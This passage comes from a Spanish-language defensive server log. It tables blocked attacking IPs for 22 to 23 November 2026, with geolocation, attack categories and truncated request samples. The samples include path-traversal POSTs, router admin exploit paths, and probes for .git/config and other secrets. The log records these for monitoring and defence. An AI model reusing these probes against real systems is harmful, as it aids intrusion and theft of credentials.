| 64 | United Kingdom (City of London) | `31.14.254.46` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 14:07:36` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | United Kingdom (City of London) | `193.176.29.5` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 14:07:36` | 1 | `\x00\x0E8r\xF0J\x9AD\x0E\xB0#\x00\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 66 | United Kingdom (City of London) | `31.14.254.24` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 14:07:36` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03]...` | Bloqueado (`DROP` + `444`) |
| 67 | United Kingdom (City of London) | `31.14.254.43` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 14:07:36` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03&...` | Bloqueado (`DROP` + `444`) |
| 68 | The Netherlands (Amsterdam) | `185.223.235.55` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 14:07:15` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | United Kingdom (Leeds) | `87.236.176.221` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 14:01:56` | 1 | `\x05\x00\x0B\x03\x10\x00\x00\x00H\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 70 | United Kingdom (Leeds) | `195.96.139.251` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 14:01:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 71 | United States (San Diego) | `66.240.223.214` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 13:52:21` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 72 | United States (San Antonio) | `40.124.116.238` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 13:44:55` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 73 | United States (Ashburn) | `98.82.14.73` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 13:25:47` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 74 | United States (Ashburn) | `44.212.41.12` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 13:25:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 75 | United States (Ashburn) | `3.82.217.164` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 13:25:32` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 76 | United States (Ashburn) | `44.211.63.124` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 13:24:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 77 | United States (Dallas) | `184.105.139.69` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 12:55:01` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\xA7t\x...` | Bloqueado (`DROP` + `444`) |
| 78 | France (Massy) | `216.180.246.206` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 12:35:07` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 79 | United States (New York) | `152.236.0.23` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 11:47:17` | 1 | `GET /cgi-bin/luci/;stok=/locale HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | United States (Pleasanton) | `199.165.159.161` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 11:46:24` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 81 | Sweden (Gävle) | `20.240.211.106` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 11:09:47` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 82 | Sweden (Gävle) | `51.12.209.120` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 10:42:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 83 | Brazil (Sengés) | `45.6.86.163` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 10:35:18` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Washington) | `34.86.195.111` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 09:37:27` | 1 | `OPTIONS / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 85 | Japan (Tokyo) | `172.105.196.91` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 08:58:22` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 86 | Pakistan (Karachi) | `101.53.225.104` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 08:42:05` | 1 | `GET /setup.cgi?next_file=netgear.cfg&todo=sys...` | Bloqueado (`DROP` + `444`) |
| 87 | Germany (Frankfurt (Oder)) | `67.213.121.219` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 08:34:29` | 1 | `GET /cgi-bin/luci/;stok=/locale HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | United States (San Antonio) | `20.65.170.9` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 08:30:29` | 1 | `GET /portal/redlion HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 89 | United States (Richardson) | `66.228.53.157` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 08:22:21` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 90 | United States (Warrenton) | `195.184.76.95` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 06:38:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 91 | United States (Warrenton) | `195.184.76.93` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 06:38:16` | 1 | `\x16\x03\x03\x02'\x01\x00\x02\x5C\x03\x03\x04...` | Bloqueado (`DROP` + `444`) |
| 92 | Belgium (Brussels) | `34.53.137.77` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 06:31:00` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 93 | United States (Los Angeles) | `172.236.254.181` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 06:27:47` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 94 | United States (Phoenix) | `20.169.84.228` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 06:10:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 95 | United States (Boydton) | `74.235.97.224` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 05:31:23` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 96 | United States (Clifton) | `45.55.89.63` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 04:51:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 97 | United Kingdom (Slough) | `46.101.86.13` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 04:51:17` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 98 | United States (Las Vegas) | `71.6.232.22` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 03:40:21` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 99 | United States (Washington) | `217.60.21.17` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-23 03:32:12` | 1 | `GET http://azenv.net/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 100 | United States (Las Vegas) | `71.6.232.20` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 01:38:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 101 | United States (Pleasanton) | `65.49.1.94` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 01:01:38` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 102 | France (Paris) | `45.90.163.37` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 00:52:11` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 103 | Germany (Frankfurt am Main) | `161.35.219.147` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 00:19:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-22 (161 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | Hong Kong (Hong Kong) | `118.193.44.104` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 00:26:36` | 21 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 2 | France (Massy) | `216.180.246.42` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 04:20:56` | 20 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 3 | Hong Kong (Chai Wan) | `156.225.1.30` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 09:49:35` | 12 | `\xFF\x00\x00\x00\x00\x00\x00\x00\x00\x7F\x03\...` | Bloqueado (`DROP` + `444`) |
| 4 | United States (Ashburn) | `18.97.26.88` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 06:07:42` | 9 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | United States (Ann Arbor) | `66.132.172.196` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 01:46:10` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | Germany (Frankfurt am Main) | `89.34.90.208` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 09:56:12` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | United Kingdom (Leeds) | `195.96.139.184` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 16:39:49` | 4 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 8 | Australia (Sydney) | `170.64.154.131` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 12:30:11` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | United States (Santa Clara) | `24.199.98.33` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 02:13:59` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | Singapore (Singapore) | `47.84.137.60` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 15:41:47` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | United States (Ann Arbor) | `66.132.172.133` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 14:46:32` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | United Kingdom (Leeds) | `195.96.139.121` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:19:41` | 3 | `0\x0C\x02\x01\x01'\x07\x02\x01\x03\x04\x00\x8...` | Bloqueado (`DROP` + `444`) |
| 13 | United Kingdom (Manchester) | `185.247.137.143` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:15:17` | 3 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 14 | United Kingdom (Leeds) | `195.96.139.52` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:42:23` | 3 | `\x13/multistream/1.0.0` | Bloqueado (`DROP` + `444`) |
| 15 | United Kingdom (Manchester) | `185.247.137.64` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:36:59` | 3 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 16 | Hong Kong (Cheung Sha Wan) | `150.107.38.251` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:26:30` | 3 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 17 | Hong Kong (Hong Kong) | `107.150.123.48` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 00:55:43` | 3 | `POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/....` | Bloqueado (`DROP` + `444`) |
| 18 | United States (Ashburn) | `18.97.26.37` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 00:31:38` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | India (Mumbai) | `193.203.162.131` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-22 20:19:41` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | United States (North Bergen) | `162.243.167.178` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-22 20:09:49` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 21 | France (Courbevoie) | `213.32.122.82` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 18:18:17` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 22 | United States (Kirkland) | `158.120.255.246` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-22 15:11:09` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | South Korea (Jeonju) | `221.159.119.6` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 14:15:57` | 2 | `GET /cgi-bin/luci/;stok=/locale?form=country&...` | Bloqueado (`DROP` + `444`) |
| 24 | United Kingdom (Leeds) | `87.236.176.141` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:22:57` | 2 | `\xD5\x12\xE2\x5C\xBBt\xD5\xCD=_?\x1F\xE0:~\xF...` | Bloqueado (`DROP` + `444`) |
| 25 | United Kingdom (Leeds) | `195.96.139.115` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:21:11` | 2 | `\x01!\x01\x01\x01\x01\x01\x01` | Bloqueado (`DROP` + `444`) |
| 26 | United Kingdom (Leeds) | `87.236.176.115` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:18:40` | 2 | `\xA4\x00\x00\x00\x00\x00\x00\x00\x08\x00\x00\...` | Bloqueado (`DROP` + `444`) |
| 27 | United Kingdom (Leeds) | `195.96.139.116` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:17:55` | 2 | `\x00\x00\x001\xFFSMBr\x00\x00\x00\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 28 | United Kingdom (Leeds) | `87.236.176.127` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:17:25` | 2 | `\x00\x9C\x00\x01\x1A+<M\x00\x01\x00\x00\x01\x...` | Bloqueado (`DROP` + `444`) |
| 29 | United Kingdom (Manchester) | `185.247.137.123` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 12:15:47` | 2 | `\x05\x01\x00` | Bloqueado (`DROP` + `444`) |
| 30 | United States (Ashburn) | `32.196.38.110` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 11:31:17` | 2 | `GET /web/login?redirect=%2Fodoo%3F HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | Germany (Frankfurt am Main) | `46.151.182.95` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 11:18:26` | 2 | `\x16\x03\x01\x05\xC7\x01\x00\x05\xC3\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 32 | United States (Minkler) | `47.77.217.82` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 09:54:20` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 33 | United States (Los Angeles) | `172.239.64.155` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 07:14:43` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | United Kingdom (Leeds) | `195.96.139.40` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:44:39` | 2 | `\xE1@\xDB'\x87` | Bloqueado (`DROP` + `444`) |
| 35 | United Kingdom (Manchester) | `185.247.137.52` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:41:23` | 2 | `0\x0C\x02\x01\x01'\x07\x02\x01\x03\x04\x00\x8...` | Bloqueado (`DROP` + `444`) |
| 36 | United Kingdom (Manchester) | `185.247.137.46` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:40:23` | 2 | `\xA4\x00\x00\x00\x00\x00\x00\x00\x08\x00\x00\...` | Bloqueado (`DROP` + `444`) |
| 37 | United Kingdom (Leeds) | `87.236.176.57` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:39:37` | 2 | `\x00\x00\x001\xFFSMBr\x00\x00\x00\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 38 | United Kingdom (Manchester) | `185.247.137.50` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:39:22` | 2 | `\x00\x00\x00\x09\x00\x03\x00\x00\x00` | Bloqueado (`DROP` + `444`) |
| 39 | United Kingdom (Leeds) | `195.96.139.57` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:38:52` | 2 | `\x00\x0E8\x92\x05J\xF0\x0BkZM\x00\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 40 | United Kingdom (Manchester) | `185.247.137.59` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 05:37:29` | 2 | `\x05\x01\x00` | Bloqueado (`DROP` + `444`) |
| 41 | United States (Los Angeles) | `172.236.228.202` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 04:58:37` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 42 | United States (Cedar Knolls) | `45.79.149.61` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 03:45:45` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 43 | United States (Cedar Knolls) | `45.79.181.251` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 02:59:49` | 2 | `\x16\x03\x01\x01` | Bloqueado (`DROP` + `444`) |
| 44 | France (Gravelines) | `85.217.140.35` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 02:00:08` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 45 | The Netherlands (Eygelshoven) | `45.74.28.185` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 01:41:04` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 46 | United States (Santa Clara) | `205.210.31.171` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 23:57:49` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 47 | Slovenia (Ljubljana) | `102.220.161.85` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 23:46:17` | 1 | `SSH-2.0-libssh_0.12.2` | Bloqueado (`DROP` + `444`) |
| 48 | Mozambique (Maputo) | `197.158.59.25` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 21:02:40` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 49 | United States (San Antonio) | `40.124.186.172` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 20:22:26` | 1 | `GET /login HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 50 | United States (North Bergen) | `137.184.217.20` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 19:12:35` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | Germany (Frankfurt am Main) | `207.154.251.196` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 18:23:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | The Netherlands (Amsterdam) | `142.93.135.91` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 18:03:51` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | Argentina (Comodoro Rivadavia) | `216.244.254.166` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 17:57:35` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 54 | United States (Des Moines) | `20.84.147.13` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 17:54:07` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | Uzbekistan (Andijan) | `87.237.233.79` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 17:04:49` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 56 | United States (Phoenix) | `172.180.64.141` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 16:52:24` | 1 | `GET /druid/index.html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | United Kingdom (Leeds) | `87.236.176.192` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 16:39:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | United States (Phoenix) | `20.169.80.191` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 15:41:40` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | United States (San Antonio) | `20.65.202.176` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 14:40:10` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 60 | United States (Hillsboro) | `91.230.168.50` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 14:31:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | Brazil (Uruaçu) | `5.188.86.198` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 13:57:24` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | Argentina (Presidencia Roque Sáenz Peña) | `170.244.188.22` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 13:33:36` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 63 | United States (Ashburn) | `18.212.171.222` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 13:26:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 64 | United States (Ashburn) | `34.229.200.237` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 13:25:18` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | United States (Ashburn) | `98.94.75.115` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 13:25:05` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | United States (Ashburn) | `3.95.170.225` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 13:24:56` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 67 | Belgium (Brussels) | `34.76.99.29` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 12:52:38` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | United States (North Bergen) | `159.89.86.75` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 12:47:42` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | United States (San Antonio) | `52.248.42.57` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 12:36:35` | 1 | `GET /actuator/health HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 70 | United Kingdom (Leeds) | `87.236.176.140` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:24:10` | 1 | `\x16\x03\x01\x01` | Bloqueado (`DROP` + `444`) |
| 71 | United Kingdom (Leeds) | `87.236.176.121` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:23:57` | 1 | `NXe\x00\x0E\x00/00IDED` | Bloqueado (`DROP` + `444`) |
| 72 | United Kingdom (Leeds) | `87.236.176.118` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:23:42` | 1 | `\xFB\x01` | Bloqueado (`DROP` + `444`) |
| 73 | United Kingdom (Leeds) | `87.236.176.125` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:23:12` | 1 | `HELFD\x00\x00\x00\x00\x00\x00\x00\xFF\xFF\xFF...` | Bloqueado (`DROP` + `444`) |
| 74 | United Kingdom (Leeds) | `87.236.176.123` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:22:42` | 1 | `l\x00\x0B\x00\x00\x00\x00\x00\x00\x00\x00\x00` | Bloqueado (`DROP` + `444`) |
| 75 | United Kingdom (Leeds) | `195.96.139.118` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:22:27` | 1 | `stats` | Bloqueado (`DROP` + `444`) |
| 76 | United Kingdom (Leeds) | `195.96.139.126` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:22:12` | 1 | `CONNECT` | Bloqueado (`DROP` + `444`) |
| 77 | United Kingdom (Manchester) | `185.247.137.121` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:21:56` | 1 | `\x01\x00\x00\x00\x00\xCD\x00\x01\x00\x00ANY-S...` | Bloqueado (`DROP` + `444`) |
| 78 | United Kingdom (Leeds) | `195.96.139.140` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:20:56` | 1 | `fox a 1 -1 fox hello` | Bloqueado (`DROP` + `444`) |
| 79 | United Kingdom (Manchester) | `185.247.137.130` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:20:41` | 1 | `\x13/multistream/1.0.0` | Bloqueado (`DROP` + `444`) |
| 80 | United Kingdom (Leeds) | `87.236.176.114` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:20:26` | 1 | `\x00x\x00\x00\x01\x00\x00\x00\x01@\x01,\x00\x...` | Bloqueado (`DROP` + `444`) |
| 81 | United Kingdom (Manchester) | `185.247.137.145` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 12:20:11` | 1 | `\xC3\x80\x00\x00\x00\x05\x01+\x0E\x01\x00` | Bloqueado (`DROP` + `444`) |
| 82 | United Kingdom (Manchester) | `185.247.137.128` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:19:26` | 1 | `\x01\x00\x00\x00\x01` | Bloqueado (`DROP` + `444`) |
| 83 | United Kingdom (Leeds) | `87.236.176.139` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-22 12:19:10` | 1 | `7\x00\x00\x00tH>\xCB\x00\x00\x00\x00\xD4\x07\...` | Bloqueado (`DROP` + `444`) |
| 84 | United Kingdom (Leeds) | `195.96.139.130` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:18:55` | 1 | `\x12\x01\x00\x1A\x00\x00\x00\x00\x00\x00\x0B\...` | Bloqueado (`DROP` + `444`) |
| 85 | United Kingdom (Leeds) | `87.236.176.116` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:18:25` | 1 | `\x10\x12\x00\x04MQTT\x05\x02\x00<\x05\x11\x00...` | Bloqueado (`DROP` + `444`) |
